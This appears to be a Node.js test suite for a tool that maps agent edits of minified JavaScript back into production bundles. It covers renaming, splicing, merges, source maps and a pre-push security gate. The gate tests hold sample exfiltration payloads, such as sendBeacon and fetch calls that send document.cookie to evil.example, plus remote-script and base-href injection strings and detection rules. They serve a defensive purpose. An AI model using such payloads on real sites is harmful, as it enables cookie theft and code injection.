import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import vm from 'node:vm';
import { TraceMap, originalPositionFor } from '@jridgewell/trace-mapping';
import { normalizeJs, applyJsManifest, buildShippedMap } from '../src/ast_transform.mjs';
import { deterministicPreName } from '../src/deterministic_prenamer.mjs';
import {
  buildSymbolTableAndAgentsMd,
  reverseMapEditedJs,
  spliceIntoProductionBundle,
  runPrePushVerificationGate,
  integrateAgentPush,
} from '../src/reverse_splice_engine.mjs';
import { scanPatchSecurity, threeWayAstMerge } from '../src/ast_three_way_merge.mjs';
import { buildWasmHotSwapShim } from '../src/wasm_hotswap.mjs';
import { rebuildWorkspaceOnce } from '../src/live_watch_loop.mjs';

const ORIGIN = { siteKey: 'k', origin: 'https://app.test', url: 'https://app.test/' };

// Capture-time projection: normalize -> prename (+ extra manifest bindings) -> apply.
function project(raw, { extra = {}, propRenames = {}, file = 'src/a.js', usePrenamer = true } = {}) {
  const norm = normalizeJs(raw).code;
  const pre = usePrenamer ? deterministicPreName(norm, { filename: file }).pre_renames : {};
  const bindings = { ...pre, ...extra };
  const applied = applyJsManifest(norm, bindings, { virtualPath: file, propRenames });
  assert.ok(applied.ok, applied.error);
  const { symbolTable } = buildSymbolTableAndAgentsMd({
    originMeta: ORIGIN,
    manifestsByPath: { [file]: { bindings, prop_renames: propRenames } },
    assetMap: { [`https://app.test/${path.posix.basename(file)}`]: file },
  });
  return { raw, norm, ws: applied.code, bindings, symbolTable, entry: symbolTable.files[file], file };
}

function reverse(P, edited, opts = {}) {
  return reverseMapEditedJs(edited, P.entry, P.symbolTable.global_reverse, { baseCode: P.ws, file: P.file, ...opts }).code;
}

function tmpDirs(t) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-ast-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  return { wsDir: path.join(root, 'ws'), ovDir: path.join(root, 'ov') };
}

// ---------------------------------------------------------------- A. scope-aware reverse mapping

const NAV_RAW = 'function A(){var e=useNavigate();var t=5;return e(t)}function B(){var t=useNavigate();var e=location.reload();return t(e)}function untouched(){return "SENTINEL"}';

test('A: same imputed name in two scopes round-trips with no edit', () => {
  const P = project(NAV_RAW);
  assert.equal(P.bindings['s1:e'], 'navigate');
  assert.equal(P.bindings['s2:t'], 'navigate');
  assert.match(P.ws, /var navigate = useNavigate\(\);\s*var t = 5;\s*return navigate\(t\);/);
  // Reverse mapping the unedited projection restores the normalized original exactly.
  assert.equal(reverse(P, P.ws), P.norm);
  // Even without a base, scoped keys resolve per scope instead of flattening navigate -> t.
  assert.equal(reverseMapEditedJs(P.ws, P.entry, P.symbolTable.global_reverse).code, P.norm);
  // An unedited asset splices to production byte-for-byte.
  const rev = reverse(P, P.ws);
  const spliced = spliceIntoProductionBundle(P.raw, rev, { baseReverseMappedCode: rev });
  assert.equal(spliced.code, P.raw);
});

test('A: Mode A splice of one edited function keeps every other byte of production', async (t) => {
  const P = project(NAV_RAW);
  const edited = P.ws.replace('var t = 5;', 'var t = 6;');
  const res = await integrateAgentPush({
    siteKey: 'k',
    baseFiles: { 'src/a.js': P.ws },
    editedFiles: { 'src/a.js': edited },
    symbolTable: P.symbolTable,
    rawAssetsByUrl: { 'https://app.test/a.js': P.raw },
    assetMap: { 'https://app.test/a.js': 'src/a.js' },
    ...tmpDirs(t),
  });
  assert.equal(res.ok, true, JSON.stringify(res.gate?.diagnostics));
  const body = res.overrides['https://app.test/a.js'].body;
  assert.ok(body.includes('var e = useNavigate();\n  var t = 6;\n  return e(t);'), body);
  assert.ok(body.endsWith('function B(){var t=useNavigate();var e=location.reload();return t(e)}function untouched(){return "SENTINEL"}'), body);
  // Runs: A() calls its own hook result with its own t.
  const calls = [];
  vm.runInNewContext(`${body};A();`, { useNavigate: () => (x) => calls.push(x), location: { reload() {} } });
  assert.deepEqual(calls, [6]);
});

test('A: unbound globals are never renamed', () => {
  // A table claiming e -> location (as old projections produced) must not touch the global.
  const ws = 'function C() {\n  var e = useLocation();\n  location.reload();\n  return e;\n}';
  const entry = { binding_keys: 'manifest', forward: { bindings: { 's1:e': 'location' } }, reverse: { bindings: { location: 'e' } } };
  assert.equal(reverseMapEditedJs(ws, entry, { bindings: { location: 'e' } }, { baseCode: ws }).code, ws);
  // Pre-v2 tables (flat digest only) are best effort but still binding-resolved.
  const legacy = { forward: { bindings: { e: 'location' } }, reverse: { bindings: { location: 'e' } } };
  assert.equal(reverseMapEditedJs(ws, legacy, {}).code, ws);
});

test('A: new locals colliding with minified names are renamed, originals keep theirs', () => {
  const P = project(NAV_RAW);
  const edited = P.ws.replace('var t = 5;', 'var t = 5;\n  var e = 7;\n  console.log(e, location.href);');
  const out = reverse(P, edited);
  assert.match(out, /var e = useNavigate\(\);\s*var t = 5;\s*var __sb_e = 7;\s*console\.log\(__sb_e, location\.href\);\s*return e\(t\);/);
  // Inner shadowing introduced by mapping: outer item(a) referenced inside inner value(a).
  const Q = project('function f(a){return function(a){return a}}', { extra: { 's1:a': 'item', 's2:a': 'value' }, usePrenamer: false });
  const capture = reverse(Q, Q.ws.replace('return value;', 'return value + item;'));
  const fn = vm.runInNewContext(`(${capture})`);
  assert.equal(fn(1)(2), 3);
});

test('A: unresolvable redeclarations surface as file:line diagnostics', async (t) => {
  const P = project('var a=1;function g(){return a}', { extra: { 's0:a': 'counter' }, usePrenamer: false });
  // `a` is an unbound global in the edit, but counter maps back to `a` at top level.
  const edited = P.ws.replace('return counter;', 'return counter + a;');
  const res = await integrateAgentPush({
    siteKey: 'k',
    baseFiles: { 'src/a.js': P.ws },
    editedFiles: { 'src/a.js': edited },
    symbolTable: P.symbolTable,
    rawAssetsByUrl: { 'https://app.test/a.js': P.raw },
    assetMap: { 'https://app.test/a.js': 'src/a.js' },
    ...tmpDirs(t),
  });
  assert.equal(res.ok, false);
  assert.equal(res.rejected, true);
  const diag = res.gate.diagnostics[0];
  assert.equal(diag.file, 'src/a.js');
  assert.equal(diag.line, 3);
  assert.match(diag.message, /^src\/a\.js:3:/);
});

test('A: renaming every binding in every scope round-trips byte-exactly (classes, patterns, labels)', async () => {
  const { parse } = await import('@babel/parser');
  const traverseMod = await import('@babel/traverse');
  const traverse = traverseMod.default.default || traverseMod.default;
  const raw = 'var a=1;function b(c,{d,e:f=2},...g){class h{m(i){return h.s+i+c}static s=1}try{L:for(let j=0;j<d;j++){if(j)continue L;a+=j}}catch(k){return k}var l=function n(o=a){return o?n(o-1):new h().m(f)};return l(g.length)}var p=class q{r(){return q}};console.log(b(1,{d:2}),new p().r()===p,location.href)';
  const norm = normalizeJs(raw).code;
  const ast = parse(norm, { sourceType: 'unambiguous' });
  const ids = new Map();
  const bindings = {};
  traverse(ast, {
    enter(p) {
      if (!p.scope || ids.has(p.scope)) return;
      const sid = ids.size;
      ids.set(p.scope, sid);
      for (const name of Object.keys(p.scope.bindings)) bindings[`s${sid}:${name}`] = `${name}Readable${sid}`;
    },
  });
  const P = project(raw, { extra: bindings, usePrenamer: false });
  const run = (code) => { const out = []; vm.runInNewContext(code, { console: { log: (...x) => out.push(x) }, location: { href: 'L' } }); return out; };
  assert.deepEqual(run(P.ws), run(norm), 'forward projection keeps behaviour');
  assert.equal(reverse(P, P.ws), P.norm);
});

test('A: appended top-level code maps reads of renamed top-level bindings and avoids their names', async (t) => {
  const P = project('var a=1;function g(){return a}', { extra: { 's0:a': 'counter' }, usePrenamer: false });
  const edited = `${P.ws}\nvar a = counter + 1;\nconsole.log(a, g());`;
  const res = await integrateAgentPush({
    siteKey: 'k',
    baseFiles: { 'src/a.js': P.ws },
    editedFiles: { 'src/a.js': edited },
    symbolTable: P.symbolTable,
    rawAssetsByUrl: { 'https://app.test/a.js': P.raw },
    assetMap: { 'https://app.test/a.js': 'src/a.js' },
    ...tmpDirs(t),
  });
  assert.equal(res.ok, true, JSON.stringify(res.gate?.diagnostics));
  assert.equal(res.spliceReports[0].strategy, 'append_to_original_asset');
  const body = res.overrides['https://app.test/a.js'].body;
  assert.equal(body, 'var a=1;function g(){return a}\n;\n\nvar __sb_a = a + 1;\nconsole.log(__sb_a, g());');
});

test('A: a function inserted before others does not shift renames onto the wrong scopes', () => {
  const P = project('function A(e){var t=1;return e+t}function B(t){return t}', { extra: { 's1:e': 'item', 's2:t': 'item' }, usePrenamer: false });
  const out = reverse(P, `function Z(q) {\n  return q;\n}\n${P.ws}`);
  assert.equal(out, `function Z(q) {\n  return q;\n}\n${P.norm}`);
});

// ---------------------------------------------------------------- B. shorthand

test('B: shorthand properties and patterns keep their keys', () => {
  const P = project('function f(a){var b=a.x;return {count:b}}', { extra: { 's1:b': 'count' }, usePrenamer: false });
  assert.match(reverse(P, P.ws.replace('count: count', 'count')), /return \{\s*count: b\s*\}/);
  assert.match(reverse(P, P.ws.replace('var count = a.x;', 'var {count = 5} = a;')), /var \{count: b = 5\} = a;/);
  assert.match(reverse(P, P.ws.replace('var count = a.x;', 'const {count} = a;')), /const \{count: b\} = a;/);
});

// ---------------------------------------------------------------- C. gate bypasses

test('C: gate scans new files, index.html edits, and parses .js as browser JavaScript', () => {
  const evil = 'navigator.sendBeacon("https://evil.example/", document.cookie);';
  const g1 = runPrePushVerificationGate({ baseFiles: { 'src/a.js': 'var a=1;' }, editedFiles: { 'src/a.js': 'var a=1;', 'src/evil.js': evil } });
  assert.equal(g1.ok, false);
  assert.equal(g1.diagnostics[0].file, 'src/evil.js');

  const base = { 'index.html': '<html><body><script>var x = 1;</script><script src="/app.js"></script></body></html>' };
  const inline = runPrePushVerificationGate({ baseFiles: base, editedFiles: { 'index.html': base['index.html'].replace('var x = 1;', 'var x = document.cookie;') } });
  assert.equal(inline.ok, false);
  assert.match(inline.diagnostics[0].message, /document_cookie/);
  const external = runPrePushVerificationGate({ baseFiles: base, editedFiles: { 'index.html': base['index.html'].replace('</body>', '<script src="https://evil.example/x.js"></script></body>') } });
  assert.equal(external.ok, false);
  assert.match(external.diagnostics[0].message, /remote_script_src/);
  const sameSite = runPrePushVerificationGate({
    baseFiles: { ...base, '.sliverback/origin.json': JSON.stringify(ORIGIN) },
    editedFiles: { 'index.html': base['index.html'].replace('</body>', '<script src="/extra.js"></script><script src="https://cdn.app.test/x.js"></script></body>') },
  });
  assert.equal(sameSite.ok, true, JSON.stringify(sameSite.diagnostics));

  const ts = runPrePushVerificationGate({ baseFiles: { 'src/a.js': 'function f(){return 1}' }, editedFiles: { 'src/a.js': 'function f(x: number): number { return 1 }' } });
  assert.equal(ts.ok, false);
  assert.equal(ts.diagnostics[0].kind, 'syntax_error');
  const jsx = runPrePushVerificationGate({ baseFiles: {}, editedFiles: { 'src/a.mjs': 'export const v = <div/>;' } });
  assert.equal(jsx.ok, false);
  const realTs = runPrePushVerificationGate({ baseFiles: {}, editedFiles: { 'src/b.ts': 'export function f(x: number): number { return x }' } });
  assert.equal(realTs.ok, true, JSON.stringify(realTs.diagnostics));
});

// ---------------------------------------------------------------- D. Mode B

test('D: Mode B overrides only changed assets, keeps load order and classic-script globals', async (t) => {
  const base = {
    'index.html': '<html><body><script src="/zeta.js"></script><script src="/app.js"></script></body></html>',
    'src/zeta.js': 'var runtime = 1;',
    'src/app.js': 'var app = runtime + 1;',
  };
  const assetMap = { 'https://app.test/': 'index.html', 'https://app.test/zeta.js': 'src/zeta.js', 'https://app.test/app.js': 'src/app.js' };
  const raw = { 'https://app.test/zeta.js': 'var runtime=1;', 'https://app.test/app.js': 'var app=runtime+1;' };

  // A new module nothing imports: appended to the last script the page loads (app.js, not zeta.js).
  const orphan = await integrateAgentPush({
    siteKey: 'k', baseFiles: base, editedFiles: { ...base, 'src/newmod.js': 'globalThis.seen = (globalThis.seen || 0) + 1;' },
    symbolTable: { files: {}, global_reverse: {} }, rawAssetsByUrl: raw, assetMap, ...tmpDirs(t),
  });
  assert.equal(orphan.ok, true, JSON.stringify(orphan.gate?.diagnostics));
  assert.equal(orphan.mode, 'mode_b_esm_rebundle');
  assert.equal(orphan.overrides['https://app.test/zeta.js'].changed, false);
  assert.equal(orphan.overrides['https://app.test/'].changed, false);
  const appBody = orphan.overrides['https://app.test/app.js'].body;
  assert.ok(appBody.startsWith('var app=runtime+1;'), appBody);
  const ctx = vm.createContext({});
  vm.runInContext(raw['https://app.test/zeta.js'], ctx);
  vm.runInContext(appBody, ctx);
  assert.equal(ctx.seen, 1, 'new module runs exactly once');
  assert.equal(ctx.app, 2, 'top-level declarations stay globals');

  // An asset that newly imports a module is bundled unwrapped; untouched assets are not overridden.
  const edited = { ...base, 'src/badge.js': 'export function badge() { return "B"; }\n', 'src/app.js': 'import { badge } from "./badge.js";\nvar app = runtime + 1;\nvar label = badge();\n' };
  const res = await integrateAgentPush({
    siteKey: 'k', baseFiles: base, editedFiles: edited,
    symbolTable: { files: {}, global_reverse: {} }, rawAssetsByUrl: raw, assetMap, ...tmpDirs(t),
  });
  assert.equal(res.ok, true, JSON.stringify(res.gate?.diagnostics));
  assert.equal(res.overrides['https://app.test/zeta.js'].changed, false);
  const bundled = res.overrides['https://app.test/app.js'].body;
  assert.doesNotMatch(bundled, /^\s*(?:import|export)\b/m);
  const ctx2 = vm.createContext({});
  vm.runInContext(raw['https://app.test/zeta.js'], ctx2);
  vm.runInContext(bundled, ctx2);
  assert.equal(ctx2.app, 2);
  assert.equal(ctx2.label, 'B');
});

test('D/L: watch-loop rebuild concatenates classic scripts in page order without a wrapper', async (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sb-watch-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, 'src'), { recursive: true });
  fs.mkdirSync(path.join(root, '.sliverback'), { recursive: true });
  fs.writeFileSync(path.join(root, 'index.html'), '<script src="/z.js"></script><script src="/a.js"></script>');
  fs.writeFileSync(path.join(root, '.sliverback', 'asset_map.json'), JSON.stringify({ 'https://app.test/': 'index.html', 'https://app.test/a.js': 'src/a.js', 'https://app.test/z.js': 'src/z.js' }));
  fs.writeFileSync(path.join(root, 'src', 'z.js'), 'var first = 1;');
  fs.writeFileSync(path.join(root, 'src', 'a.js'), 'var second = first + 1;\nvar done = await Promise.resolve(1);');
  const out = path.join(root, 'out.js');
  const res = await rebuildWorkspaceOnce(root, { outFile: out });
  assert.equal(res.ok, true, JSON.stringify(res));
  const code = fs.readFileSync(out, 'utf8');
  assert.ok(code.indexOf('first = 1') < code.indexOf('second = first + 1'), code);
  assert.doesNotMatch(code, /\(\(\) => \{|\(function\s*\(\)/);
});

// ---------------------------------------------------------------- E/F. property reverse map

test('E/F: property renames invert in every property position, never binding renames', () => {
  const P = project('function f(x,y){return x.a+y.a}', { propRenames: { a: 'userId' }, usePrenamer: false });
  const edited = 'function f(x, y) {\n  const userId = 1;\n  send({ userId });\n  x?.userId;\n  class K { userId() {} static userId = 1; }\n  const o = { userId() {}, get userId() { return 1; } };\n  const { userId: u } = y;\n  L: for (;;) break L;\n  return x.userId + y.userId;\n}';
  const out = reverse(P, edited);
  assert.equal(out, 'function f(x, y) {\n  const userId = 1;\n  send({ a: userId });\n  x?.a;\n  class K { a() {} static a = 1; }\n  const o = { a() {}, get a() { return 1; } };\n  const { a: u } = y;\n  L: for (;;) break L;\n  return x.a + y.a;\n}');
  // Binding renames never touch optional-member properties, method/class keys or labels.
  const Q = project('function f(e){return e}', { extra: { 's1:e': 'item' }, usePrenamer: false });
  const out2 = reverse(Q, 'function f(item) {\n  const o = { item() {} };\n  class C { item = 1; #item = 2; item() {} }\n  item: for (;;) break item;\n  return o?.item ?? item;\n}');
  assert.equal(out2, 'function f(e) {\n  const o = { item() {} };\n  class C { item = 1; #item = 2; item() {} }\n  item: for (;;) break item;\n  return o?.item ?? e;\n}');
});

// ---------------------------------------------------------------- G. duplicate keys

test('G: duplicate top-level keys fall back to the whole asset', () => {
  const prod = 'var a=1;\nfunction f(){return 1}\nvar a=2;\nconsole.log(a,f());';
  const edited = 'var a=1;\nfunction f(){return 42}\nvar a=2;\nconsole.log(a,f());';
  const r = spliceIntoProductionBundle(prod, edited, { baseReverseMappedCode: prod });
  assert.equal(r.strategy, 'whole_asset_reverse_mapped');
  assert.equal(r.code, edited);
});

// ---------------------------------------------------------------- H. class strings

test('H: strings are untouched unless class renames were applied, and mapping is linear', () => {
  const classes = {};
  for (let i = 0; i < 1500; i++) classes[`x${i.toString(36)}`] = `cls-${i}`;
  classes.x1 = 'button';
  classes.x2 = 'header';
  const st = buildSymbolTableAndAgentsMd({ originMeta: ORIGIN, manifestsByPath: { 'src/a.js': { classes, bindings: {} } } }).symbolTable;
  const code = 'el.type = "button"; fetch("/api/header/list"); var cls = "btn button header"; import("./button.js");';
  assert.equal(reverseMapEditedJs(code, st.files['src/a.js'], st.global_reverse).code, code);
  const applied = { ...st.files['src/a.js'], classes_applied: true };
  const out = reverseMapEditedJs(code, applied, st.global_reverse).code;
  assert.match(out, /var cls = "btn x1 x2"/);
  assert.match(out, /fetch\("\/api\/header\/list"\)/);
  assert.match(out, /import\("\.\/button\.js"\)/);
  let big = '';
  for (let i = 0; i < 10000; i++) big += `f("s${i} button text");\n`;
  const t0 = Date.now();
  reverseMapEditedJs(big, applied, st.global_reverse);
  assert.ok(Date.now() - t0 < 5000, `took ${Date.now() - t0}ms`);
});

// ---------------------------------------------------------------- I. globals in the forward pass

test('I: forward renames never shadow browser or program globals', () => {
  const src = 'function C(){ var e = (0, r.useLocation)(); if (e.pathname === "/x") location.reload(); return e.pathname + location.search }';
  const pre = deterministicPreName(src, { filename: 'src/x.js' });
  assert.equal(pre.pre_renames['s1:e'], 'routeLocation');
  const out = applyJsManifest(src, pre.pre_renames).code;
  assert.match(out, /location\.reload\(\)/);
  assert.match(out, /routeLocation\.pathname/);
  const forced = applyJsManifest('function f(e){ var u = location.href; return e + u; }', { 's1:e': 'location' });
  assert.equal(forced.stats.applied, 0);
  assert.match(forced.code, /function f\(e\)/);
  const unbound = applyJsManifest('function f(e){ return e + helperGlobal; }', { 's1:e': 'helperGlobal' });
  assert.equal(unbound.stats.applied, 0);
});

// ---------------------------------------------------------------- J. security scan

test('J: security scan catches aliases and ignores same-site relative URLs', () => {
  const flagged = (code) => scanPatchSecurity('', code, { siteOrigin: 'https://app.test/' }).violations.map((v) => v.rule);
  for (const [code, rule] of [
    ['Function("return 1")()', 'eval_or_function'],
    ['window.eval("1")', 'eval_or_function'],
    ['(0,eval)("1")', 'eval_or_function'],
    ['setTimeout("alert(1)", 0)', 'eval_or_function'],
    ['window.document.cookie', 'document_cookie'],
    ['document["cookie"]', 'document_cookie'],
    ['import("https://evil.example/x.js")', 'remote_script_inject'],
    ['fetch("//evil.example/x")', 'external_fetch'],
    ['var x = new XMLHttpRequest(); x.open("POST", "https://evil.example/c")', 'external_fetch'],
    ['document.createElement("SCRIPT")', 'remote_script_inject'],
    ['navigator["sendBeacon"]("//evil.example")', 'send_beacon'],
    ['new WebSocket("wss://evil.example/ws")', 'websocket'],
  ]) {
    assert.ok(flagged(code).includes(rule), `${code} -> ${flagged(code)}`);
  }
  for (const code of [
    'navigator.sendBeacon("/analytics", data)',
    'new WebSocket("wss://" + location.host + "/ws")',
    'new WebSocket(`/ws`)',
    'fetch("/api/login")',
    'fetch("https://api.app.test/v1")',
    'x.open("GET", "/api/list")',
    'obj.eval("x")',
  ]) {
    assert.deepEqual(flagged(code), [], code);
  }
});

// ---------------------------------------------------------------- K. wasm patch factory

test('K: wasm patch factory exposes every exported function form', () => {
  const namesOf = (code) => {
    const shim = buildWasmHotSwapShim({ editedJsCode: code, wasmUrl: 'x.wasm' });
    const body = JSON.parse(shim.match(/factoryBody: (".*")\s*\}\);\n/)[1]);
    const out = new Function('wasmExports', 'memory', 'memViews', body)({}, null, {});
    return Object.entries(out).filter(([, v]) => typeof v === 'function').map(([k]) => k).sort();
  };
  assert.deepEqual(namesOf('export const add = (a, b) => a + b;'), ['add']);
  assert.deepEqual(namesOf('export default function add(a, b) { return a + b }'), ['add', 'default']);
  assert.deepEqual(namesOf('function add(a, b) { return a + b }\nexport { add as sum };'), ['sum']);
  assert.deepEqual(namesOf('export async function* gen() {}\nexport function* g2() {}'), ['g2', 'gen']);
});

// ---------------------------------------------------------------- M. shipped source map

test('M: shipped map aligns tokens even when normalization changes the token count', () => {
  const shipped = 'var a=!0;f(a);g(a);';
  const norm = normalizeJs(shipped);
  const applied = applyJsManifest(norm.code, { a: 'enabled' }, { virtualPath: 'src/x.js' });
  const built = buildShippedMap({ shipped, file: 'x.js', modules: [{ path: 'src/x.js', code: applied.code, map: applied.sourcemap }] });
  assert.ok(built.map, JSON.stringify(built.report));
  const tm = new TraceMap(built.map);
  const lines = applied.code.split('\n');
  for (const needle of ['f(', 'g(']) {
    const o = originalPositionFor(tm, { line: 1, column: shipped.indexOf(needle) });
    assert.equal(lines[o.line - 1].slice(o.column, o.column + 2), needle);
  }
  // Without a readable map, token streams that do not align yield no map rather than a wrong one.
  const none = buildShippedMap({ shipped, file: 'x.js', modules: [{ path: 'src/x.js', code: applied.code }] });
  assert.equal(none.map, null);
});

// ---------------------------------------------------------------- regressions

test('Mode A splice keeps comma-joined declarations in place instead of re-appending them', () => {
  for (const raw of [
    'var e=document.getElementById("checkout-form"),n=0;function g(){return e}',
    'const a=1,b=2;function f(){return a}',
  ]) {
    const base = normalizeJs(raw).code;
    const edited = base.replace(/return (\w+);/, 'return [$1];');
    assert.notEqual(edited, base);
    const rev = reverseMapEditedJs(edited, {}, {}, { baseCode: base, file: 'a.js' }).code;
    const baseRev = reverseMapEditedJs(base, {}, {}, { baseCode: base, file: 'a.js' }).code;
    const r = spliceIntoProductionBundle(raw, rev, { baseReverseMappedCode: baseRev });
    assert.equal(r.ok, true);
    const head = raw.slice(0, raw.indexOf(';') + 1);
    assert.ok(r.code.startsWith(head), r.code);
    assert.equal(r.code.split(head.slice(0, 5)).length - 1, 1, `declarations re-appended:\n${r.code}`);
    assert.doesNotThrow(() => new vm.Script(r.code));
  }
});

test('three-way merge keeps $ patterns literal and carries an upstream rename into the user edit', () => {
  const base = 'function f() {\n  const a = 1;\n  const b = 2;\n}\n';
  const right = 'function f() {\n  const a = 1;\n  const b = 3;\n}\n';
  for (const lit of ['"$$typeof"', '"$&!"', '"$\'"', '"$`"']) {
    const left = base.replace('const a = 1', () => `const a = ${lit}`);
    const m = threeWayAstMerge(base, left, right);
    assert.equal(m.clean, true);
    assert.ok(m.merged_code.includes(`const a = ${lit};`) && m.merged_code.includes('const b = 3;'), m.merged_code);
  }

  const renamed = threeWayAstMerge(
    'function a(n){return n?a(n-1):0}\na(3);\n',
    'function a(n){return n?a(n-1):1}\na(3);\n',
    'function b(n){return n?b(n-1):0}\nb(3);\n',
  );
  assert.equal(renamed.clean, true);
  assert.doesNotMatch(renamed.merged_code, /\ba\(/, renamed.merged_code);
  const ctx = vm.createContext({});
  vm.runInContext(`${renamed.merged_code}\nglobalThis.out = b(3);`, ctx);
  assert.equal(ctx.out, 1, 'user edit kept under the new name');

  // The new name is already taken inside the user's version: conflict instead of a dangling reference.
  const clash = threeWayAstMerge('function a(){return 1}\na();\n', 'function a(){const b=2;return b}\na();\n', 'function b(){return 1}\nb();\n');
  assert.equal(clash.clean, false);
});

test('new modules inlined into index.html keep $ patterns literal', async (t) => {
  const html = '<!doctype html><html><head><title>t</title></head><body><p>hi</p></body></html>';
  const res = await integrateAgentPush({
    siteKey: 'k', baseFiles: { 'index.html': html },
    editedFiles: { 'index.html': html, 'src/new.js': 'globalThis.k = ["a$$b", "$&", "$\'"];\n' },
    symbolTable: { files: {}, global_reverse: {} }, rawAssetsByUrl: {}, assetMap: { 'https://app.test/': 'index.html' }, ...tmpDirs(t),
  });
  assert.equal(res.ok, true, JSON.stringify(res.gate?.diagnostics));
  const body = res.overrides['https://app.test/'].body;
  assert.ok(body.includes('"a$$b"') && body.includes('"$&"'), body);
  assert.ok(body.trimEnd().endsWith('</body></html>'), body);
});

test('prenamer keys a block-level var by its function scope so the rename applies', () => {
  const norm = normalizeJs('function f(x){if(x){var e=document.getElementById("checkout-form");e.focus()}return e}').code;
  const pre = deterministicPreName(norm, { filename: 'a.js' }).pre_renames;
  const applied = applyJsManifest(norm, pre, { virtualPath: 'a.js' });
  assert.ok(applied.ok, applied.error);
  assert.doesNotMatch(applied.code, /\be\b/, applied.code);
  assert.match(applied.code, /return checkoutForm;/);
});

test('HTML push gate: <base href>, backslash URLs and legacy JavaScript script types cannot sneak in remote code', () => {
  const base = '<!doctype html><html><head><title>t</title></head><body><script src="/app.js"></script></body></html>';
  const gate = (html, siteOrigin) => runPrePushVerificationGate({
    baseFiles: { 'index.html': base },
    editedFiles: { 'index.html': html },
    siteOrigin,
  });
  for (const siteOrigin of ['https://shop.example.com/', '']) {
    const offSiteBase = gate(base.replace('<head>', '<head><base href="https://evil.example/">'), siteOrigin);
    assert.equal(offSiteBase.ok, false, 'off-site <base href> re-points existing relative scripts');
    assert.match(offSiteBase.diagnostics.map((d) => d.message).join('\n'), /remote_base_href/);
    const viaBase = gate(base.replace('<head>', '<head><base href="https://evil.example/">').replace('</body>', '<script src="x.js"></script></body>'), siteOrigin);
    assert.equal(viaBase.ok, false);
    const backslash = gate(base.replace('</body>', '<script src="/\\evil.example/x.js"></script></body>'), siteOrigin);
    assert.equal(backslash.ok, false, 'a /\\host URL is protocol-relative to the browser');
    const legacyType = gate(base.replace('</body>', '<script type="text/javascript1.5">fetch("https://evil.example/?" + document.cookie)</script></body>'), siteOrigin);
    assert.equal(legacyType.ok, false, 'text/javascript1.5 executes as JavaScript');
    const sameSite = gate(base.replace('<head>', '<head><base href="/sub/">').replace('</body>', '<script src="x.js"></script></body>'), siteOrigin);
    assert.equal(sameSite.ok, true, JSON.stringify(sameSite.diagnostics));
  }
});
